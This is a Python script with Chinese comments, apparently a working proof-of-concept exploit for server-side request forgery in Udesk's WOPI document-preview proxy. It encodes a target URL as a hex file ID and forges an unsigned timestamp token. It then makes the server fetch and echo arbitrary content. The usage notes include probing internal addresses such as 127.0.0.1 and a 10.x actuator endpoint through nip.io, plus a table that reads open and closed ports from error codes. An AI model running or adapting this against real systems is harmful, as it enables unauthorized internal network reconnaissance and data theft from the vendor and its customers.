#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Udesk 白标文档预览代理 (preview-proxy.s<N>.udeskglobal.com) WOPI 接口
零鉴权任意 URL 抓取 + 响应体回显  ==  server-side request validation / 非盲 SSRF

契约逆向自客服前端 im_client/main.<hash>.js 的 checkFileCanPreview()：
    var link = "https://preview-proxy." + host.match(/s(9|11|12)\.udeskglobal\.com$/)[0]
             + "/preview/wopi/files/" + ne(url) + "/documents";
    ne(e,t) = encodeURIComponent(decodeURIComponent(e)).replace(/%2F/g, "/")
              后逐字符 charCodeAt(i).toString(16) 拼接

    => 文件 ID 就是目标 URL 的字符码十六进制（服务端解码后当 URL 去抓）
    => access_token = hex("oss_" + 当前 unix 秒)，无签名；实测 now-3600 拒绝、now+86400 接受

用法:
  python3 udesk_wopi_preview_proxy_ssrf.py \
      --proxy https://preview-proxy.s9.udeskglobal.com \
      'https://example.com/robots.txt'

  # 只做零鉴权签票（不触发抓取）：
  python3 udesk_wopi_preview_proxy_ssrf.py --documents-only 'https://example.com/a.pdf'

  # 内网/端口 oracle（IP 字面量会被产品拒绝，必须用通配 DNS 承载）：
  python3 udesk_wopi_preview_proxy_ssrf.py 'http://a-127-0-0-1.nip.io/x'
  python3 udesk_wopi_preview_proxy_ssrf.py 'http://a-10-80-175-21.nip.io/actuator/'

判据:
  200 + content-disposition: attachment; filename=<上游路径>  body 与自控对象逐字节一致 => 成立
  400 "预览文件不存在"            => 上游 404（主机:端口可达）
  500 ClientException SocketException => TCP 拒绝（端口关闭）
  400 "时间戳过期, 请重新点击预览"  => token 时间戳越界
  500 ArrayIndexOutOfBoundsException / NumberFormatException => token 格式校验极弱
"""
import argparse
import sys
import time
from urllib.parse import quote, unquote

import requests


def js_encode_uri_component(s: str) -> str:
    """等价 JS encodeURIComponent：不转义 A-Za-z0-9 - _ . ! ~ * ' ( )"""
    return quote(s, safe="!~*'()")


def ne(url: str) -> str:
    """目标 URL -> WOPI 文件 ID（逐字符 charCode 十六进制拼接）

    注意：JS 的 charCodeAt 返回 UTF-16 码元，本实现对 BMP 内的字符（含全部 ASCII）
    与 JS 完全等价；URL 含 emoji/增补平面字符时需改为按 utf-16-le 取码元。
    """
    u = js_encode_uri_component(unquote(url))
    u = u.replace("%2F", "/")          # 前端先把 %2F 还原成字面 '/'
    return "".join(format(ord(c), "x") for c in u)


def wopi_token(epoch: int = None) -> str:
    """access_token = hex('oss_<unix 秒>')，无签名"""
    ts = int(time.time()) if epoch is None else int(epoch)
    return ("oss_%d" % ts).encode().hex()


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--proxy", default="https://preview-proxy.s9.udeskglobal.com",
                    help="preview-proxy.s<N>.udeskglobal.com，N 需与租户主机 <tenant>.s<N> 一致")
    ap.add_argument("--ts-offset", type=int, default=0,
                    help="token 时间戳偏移秒（负=过期对照，正=未来时间戳）")
    ap.add_argument("--documents-only", action="store_true",
                    help="只请求 /documents 看 302 票据，不触发抓取")
    ap.add_argument("--max-bytes", type=int, default=65536)
    ap.add_argument("url", help="要让服务端抓取的 http/https URL")
    a = ap.parse_args()

    s = requests.Session()
    s.trust_env = False       # 关键：不吃系统代理，否则拿到的是代理页/被改写的错误码
    base = a.proxy.rstrip("/")
    fid = ne(a.url)
    tok = wopi_token(time.time() + a.ts_offset)

    print("[*] target   :", a.url)
    print("[*] fileid   :", fid)
    print("[*] token    :", tok, "(= hex of 'oss_%d')" % (time.time() + a.ts_offset))

    # ① 零鉴权签票：/documents 应 302，Location 里带 access_token
    r1 = s.get("%s/preview/wopi/files/%s/documents" % (base, fid),
               allow_redirects=False, timeout=30)
    print("[1] /documents ->", r1.status_code)
    loc = r1.headers.get("Location")
    if loc:
        print("    Location:", loc)
    if a.documents_only:
        return 0

    # ② 抓取并回显：/contents?access_token=<hex>
    r2 = s.get("%s/preview/wopi/files/%s/contents" % (base, fid),
               params={"access_token": tok}, timeout=90)
    print("[2] /contents  ->", r2.status_code,
          "len=%d" % len(r2.content),
          "ct=%s" % r2.headers.get("content-type"))
    cd = r2.headers.get("content-disposition")
    if cd:
        print("    content-disposition:", cd)

    body = r2.content[: a.max_bytes]
    sys.stdout.write("\n---- body (first %d bytes) ----\n" % len(body))
    sys.stdout.flush()
    sys.stdout.buffer.write(body)
    sys.stdout.buffer.write(b"\n")
    return 0 if r2.status_code == 200 else 1


if __name__ == "__main__":
    sys.exit(main())